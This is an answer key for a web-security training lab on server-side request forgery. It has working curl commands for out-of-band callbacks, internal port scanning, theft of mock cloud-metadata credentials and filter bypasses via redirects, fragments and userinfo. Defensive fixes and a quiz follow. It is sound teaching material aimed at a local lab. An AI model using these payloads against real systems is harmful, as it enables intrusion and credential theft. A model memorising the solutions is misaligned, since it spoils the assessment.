# Answers: Server-Side Request Forgery (SSRF)

Course: WEB-200, Module 10 · Level 200 (OSWA)

Full worked solutions to `lab/README.md`. All commands run from the host with the lab up
(`docker compose up -d --build` in `lab/`). The fetcher is on `http://localhost:8080`, your OOB
listener on `http://localhost:9001`. A helper used throughout:

```bash
enc() { python3 -c "import sys,urllib.parse;print(urllib.parse.quote(sys.argv[1]))" "$1"; }
```

Expected outputs are shown trimmed. Container IPs (e.g. `172.19.0.x`) vary between runs.

---

## Exercise 1 — Prove the fetch happens on the server

```bash
curl -s "http://localhost:8080/fetch?url=http://oob:9001/ex1-$(date +%s)"
curl -s http://localhost:9001/_log
```

Output:

```
=== server-side fetch result ===
requested : http://oob:9001/ex1-1700000000
final url : http://oob:9001/ex1-1700000000
status    : 200
length    : 36 bytes
--- body (truncated to 4096) ---
callback received: /ex1-1700000000

=== OOB callback log (1 hits) ===
06:10:23  src=172.19.0.2  GET /ex1-1700000000
```

**Reasoning.** You asked `localhost:8080`, but the callback in the log is sourced from
`172.19.0.2` — the **fetcher container**, not your host (`127.0.0.1`). That source IP is the proof
that the *server* opened the connection. Everything else in the module depends on this: the server
reaches destinations from its own network position, which is why it can touch things you cannot.

---

## Exercise 2 — Confirm blind SSRF out-of-band

```bash
curl -s "http://localhost:8080/webhook?url=http://oob:9001/blind-$(date +%s)"   # -> "accepted"
curl -s http://localhost:9001/_log | tail -2
```

Output:

```
accepted
06:11:40  src=172.19.0.2  GET /blind-1700000100
```

**Reasoning.** `/webhook` returns the fixed string `accepted` no matter what the upstream did — the
response is fully suppressed, so this is **blind** SSRF. You cannot read fetched content, but the
unique path landing in a listener you control proves the request was made. The OOB callback *is* the
confirmation; it is also, in the real world, your exfiltration channel (encode data into the path or
hostname). Pick a unique token per test so concurrent experiments do not confuse the log.

---

## Exercise 3 — Internal port scan

```bash
for p in 22 80 5000 6379 9999; do
  echo "== internal:$p =="
  curl -s "http://localhost:8080/fetch?url=http://internal:$p/" | head -1
done
```

Output (first line of each):

```
== internal:22 ==
CONNECTION ERROR (port likely closed/refused): ...port=22... Connection refused
== internal:80 ==
CONNECTION ERROR (port likely closed/refused): ...port=80... Connection refused
== internal:5000 ==
=== server-side fetch result ===
== internal:6379 ==
CONNECTION ERROR (port likely closed/refused): ...port=6379... Connection refused
== internal:9999 ==
CONNECTION ERROR (port likely closed/refused): ...port=9999... Connection refused
```

| Port | Result line | State |
|------|-------------|-------|
| 22 | `CONNECTION ERROR … refused` | closed |
| 80 | `CONNECTION ERROR … refused` | closed |
| 5000 | `=== server-side fetch result === / status : 200` | **open (HTTP)** |
| 6379 | `CONNECTION ERROR … refused` | closed |
| 9999 | `CONNECTION ERROR … refused` | closed |

**Reasoning.** The **status/error line** of the `/fetch` output distinguishes the states: an open HTTP
port returns a real response (`status : 200`), a closed port returns `CONNECTION ERROR … refused`
(the TCP RST), and a truly firewalled port would hang to the fetcher's 3-second `TIMEOUT`. That
three-way difference turns the fetcher into a port scanner for a host you cannot address directly.
Only `internal:5000` is open. (`ffuf -u "http://localhost:8080/fetch?url=http://internal:FUZZ/" -w
ports.txt -mr "status    : 200"` scales this up.)

---

## Exercise 4 — Read the internal-only service

```bash
curl -s "http://localhost:8080/fetch?url=http://internal:5000/"        # enumerate
curl -s "http://localhost:8080/fetch?url=http://internal:5000/secret"  # read the flag
```

Output (second call, trimmed):

```
--- body (truncated to 4096) ---
internal_secret=WEB200-SSRF-INTERNAL-7b3f9c2e
```

**Flag:** `WEB200-SSRF-INTERNAL-7b3f9c2e`.

**Reasoning.** The index lists `/secret` and `/healthz`; `/secret` returns the planted value. Recall
from Setup that `curl http://internal:5000/secret` **from your host** fails — the name does not
resolve and no port is published. The internal service has no authentication because it assumes the
network is a trust boundary; SSRF collapses that boundary by borrowing the fetcher's reachability.

---

## Exercise 5 — Reach the mock metadata endpoint

```bash
curl -s "http://localhost:8080/fetch?url=http://169.254.169.254/latest/meta-data/iam/security-credentials/"
curl -s "http://localhost:8080/fetch?url=http://169.254.169.254/latest/meta-data/iam/security-credentials/web200-demo-role"
```

Output (second call, trimmed):

```
--- body (truncated to 4096) ---
{
  "Code": "Success",
  "AccessKeyId": "AKIA_WEB200_LAB_EXAMPLE",
  "SecretAccessKey": "WEB200-SSRF-IMDS-a91c47f0",
  "Token": "FAKE-SESSION-TOKEN-web200-ssrf-lab-do-not-use",
  "Expiration": "2099-01-01T00:00:00Z"
}
```

**Flag (`SecretAccessKey`):** `WEB200-SSRF-IMDS-a91c47f0`.

**Reasoning.** The first call returns the role name (`web200-demo-role`); appending it to the path
returns the role's credentials. This models **IMDSv1**: a plain unauthenticated `GET` from the
instance succeeds, so a GET-only SSRF with no header control is enough to lift credentials. In a real
breach these would be replayed against the cloud API; here they are a flag. IMDSv2 would require a
`PUT` to `/latest/api/token` with a special header first, which most SSRF primitives cannot do.

---

## Exercise 6 — Bypass the denylist with a redirect

```bash
FILTER_MODE=deny docker compose up -d --force-recreate fetcher   # run in lab/
sleep 2
# Direct request is refused:
curl -s "http://localhost:8080/fetch?url=http://169.254.169.254/latest/meta-data/"
# Redirect bypass via your listener:
TO=$(enc 'http://169.254.169.254/latest/meta-data/iam/security-credentials/web200-demo-role')
curl -s "http://localhost:8080/fetch?url=http://oob:9001/r?to=$TO"
```

Output:

```
REFUSED by filter (deny): blocked host substring: 169.254.169.254
...
final url : http://169.254.169.254/latest/meta-data/iam/security-credentials/web200-demo-role
--- body (truncated to 4096) ---
{ ... "SecretAccessKey": "WEB200-SSRF-IMDS-a91c47f0", ... }
```

**Reasoning.** The denylist checks the hostname of the **first** URL only. `oob` is not on the list,
so the request is allowed; the listener answers `302 Location: http://169.254.169.254/…`; the HTTP
client **follows the redirect by default** and connects to the blocked host, which the filter never
re-inspects. Notice `final url` shows the metadata host — the client went there despite the filter.
Redirect following is the single most reliable SSRF filter bypass.

---

## Exercise 7 — Bypass the substring allowlist

```bash
FILTER_MODE=allow docker compose up -d --force-recreate fetcher   # run in lab/
sleep 2
# Refused - the trusted string is absent:
curl -s "http://localhost:8080/fetch?url=http://169.254.169.254/latest/meta-data/"
# Bypass: put the trusted string in a fragment (not sent on the wire):
curl -s "http://localhost:8080/fetch?url=http://169.254.169.254/latest/meta-data/iam/security-credentials/web200-demo-role%23imagecache.lab"
```

Output:

```
REFUSED by filter (allow): url must reference the trusted host (imagecache.lab)
...
final url : http://169.254.169.254/latest/meta-data/iam/security-credentials/web200-demo-role#imagecache.lab
--- body (truncated to 4096) ---
{ ... "SecretAccessKey": "WEB200-SSRF-IMDS-a91c47f0", ... }
```

Equivalent bypasses: a query param (`…/web200-demo-role?x=imagecache.lab`) or userinfo
(`http://imagecache.lab@169.254.169.254/…` — here the authority's **host** is `169.254.169.254` and
`imagecache.lab` is just a username the server ignores).

**Reasoning.** The allowlist is a substring (`in`) test against the whole URL, not a parse-and-compare
of the real host. The fragment (`#…`) satisfies the string match but is stripped by the client before
the request is sent; the query is sent but changes nothing about which host is contacted; userinfo
sits before the `@` and does not change the authority's host. In all three the socket still connects
to `169.254.169.254`. Conflating "the trusted string appears" with "the request goes to the trusted
host" is the bug.

---

## Exercise 8 — Capstone: read the internal secret through the filter

With `FILTER_MODE=deny` (blocks the substring `internal`):

```bash
# Direct read is refused:
curl -s "http://localhost:8080/fetch?url=http://internal:5000/secret"
# In-band bypass via redirect:
TO=$(enc 'http://internal:5000/secret')
curl -s "http://localhost:8080/fetch?url=http://oob:9001/r?to=$TO" | grep -E 'final url|internal_secret'
# Extra credit - same via the BLIND endpoint, confirm in the OOB log:
curl -s "http://localhost:8080/webhook?url=http://oob:9001/r?to=$TO" >/dev/null
curl -s http://localhost:9001/_log | tail -2
```

Output:

```
REFUSED by filter (deny): blocked host substring: internal
final url : http://internal:5000/secret
internal_secret=WEB200-SSRF-INTERNAL-7b3f9c2e
...
06:11:00  src=172.19.0.2  GET /r?to=http://internal:5000/secret
```

**Flag:** `WEB200-SSRF-INTERNAL-7b3f9c2e`, retrieved while the filter is active.

**Reasoning.** The redirect carries the fetcher to `internal:5000` after the filter has already
passed the `oob` host. The blind path proves the same request fires even when no content is returned —
the listener records the redirect fetch, and in a real engagement you would chain a second redirect so
the secret itself lands in your log.

**How to stop it on the server side (two sentences).** Resolve the requested host yourself, reject any
result in loopback/link-local/private ranges (which covers `internal` and `169.254.169.254`), and
connect to that validated IP rather than re-resolving — closing the rebinding window. Disable
cross-host redirect following (or re-run the same IP validation on every `Location:`), restrict schemes
to `http(s)`, and enforce the whole thing at an egress allowlist/proxy so an application bug cannot
bypass it.

Reset when done: `docker compose down -v` (or `FILTER_MODE=off docker compose up -d --force-recreate`).

---

## Self-check quiz

1. In one sentence, what distinguishes SSRF from CSRF (Module 03)?
2. You find a `url=` parameter but the response is always a fixed `"accepted"`. How do you confirm a
   vulnerability exists, and what is your evidence?
3. Why does the *source IP* of a callback matter when confirming SSRF?
4. Through an in-band fetcher, how do you tell an **open** internal port from a **closed** one and
   from a **filtered** one?
5. Why can an SSRF read an internal service that has no login, even though that service is "not on the
   internet"?
6. What is `169.254.169.254`, why is it reachable only via SSRF (not from your laptop), and what does
   IMDSv1 return that makes it a prime target?
7. A filter blocks any hostname containing `169.254.169.254`. Give a reliable bypass that needs no
   alternate IP encoding, and explain why it works.
8. A filter requires the string `trusted.example` to appear in the URL. Give two ways to satisfy the
   check while connecting elsewhere.
9. Name two URL schemes besides `http(s)` that matter to SSRF and what each buys an attacker.
10. What is DNS rebinding in the SSRF context, and what single server-side practice defeats both it
    and alternate IP encodings?

### Answers

1. SSRF makes the **server** issue an attacker-influenced request from its own network position; CSRF
   makes the **victim's browser** issue a request to the app using the victim's session. (Server as
   confused deputy vs. browser as confused deputy.)
2. Point the parameter at a listener you control and watch for the callback — this is **blind** SSRF,
   confirmed out-of-band. The evidence is the request arriving at your listener (a uniquely named path
   you chose), not any content reflected to you.
3. The callback must originate from the **application/server** (its container/host IP), not from your
   own machine. A hit sourced from the server proves the server made the request; a hit from your own
   IP would only prove your `curl` worked and says nothing about SSRF.
4. **Open:** a real HTTP response/status comes back. **Closed:** an immediate connection error
   (TCP RST / "connection refused"). **Filtered:** the request hangs until the client's timeout. The
   status/error line (and timing) of the fetch output encodes the port state.
5. Internal services often treat network reachability as authentication ("if you can reach me you are
   trusted") and skip auth. SSRF reaches them from inside using the server's position, so that implicit
   trust is handed to the attacker.
6. It is the **cloud instance metadata service (IMDS)**, a link-local address reachable only from the
   instance itself — which is why only code on the instance (or an SSRF into it) can hit it, and why
   it is unreachable from your laptop. **IMDSv1** answers unauthenticated GETs, including the
   instance's temporary **IAM role credentials**, making a GET-only SSRF enough to steal them.
7. **Redirect:** send the server to a host the filter allows, and have that host return
   `302 Location: http://169.254.169.254/…`. HTTP clients follow redirects by default and the filter
   checked only the first URL's host, so the final connection goes to the blocked address.
8. (a) Put it in a **fragment** — `http://169.254.169.254/path#trusted.example` — which the client
   strips before sending. (b) Put it in **userinfo** — `http://trusted.example@169.254.169.254/…` —
   where it is a username, not the authority host. (Also a query parameter `?x=trusted.example`.) All
   keep `169.254.169.254` as the real host.
9. `file://` → read local files (overlaps Directory Traversal). `gopher://` → smuggle an arbitrary TCP
   payload line-by-line, letting SSRF speak other protocols (e.g. Redis/SMTP). (`dict://`, `ftp://`,
   `ldap://` are also worth knowing.) Restricting schemes to `http(s)` removes these.
10. DNS rebinding is a time-of-check/time-of-use gap: the filter resolves an attacker-controlled name
    to a safe IP and allows it, then the HTTP client re-resolves the same name — now pointing at an
    internal/link-local IP — when it connects. The fix: **resolve once, validate the resolved IP
    against blocked ranges, and connect to that exact IP** (never re-resolve), which also defeats
    decimal/hex/octal/IPv6-mapped encodings because validation happens on the resolved address.
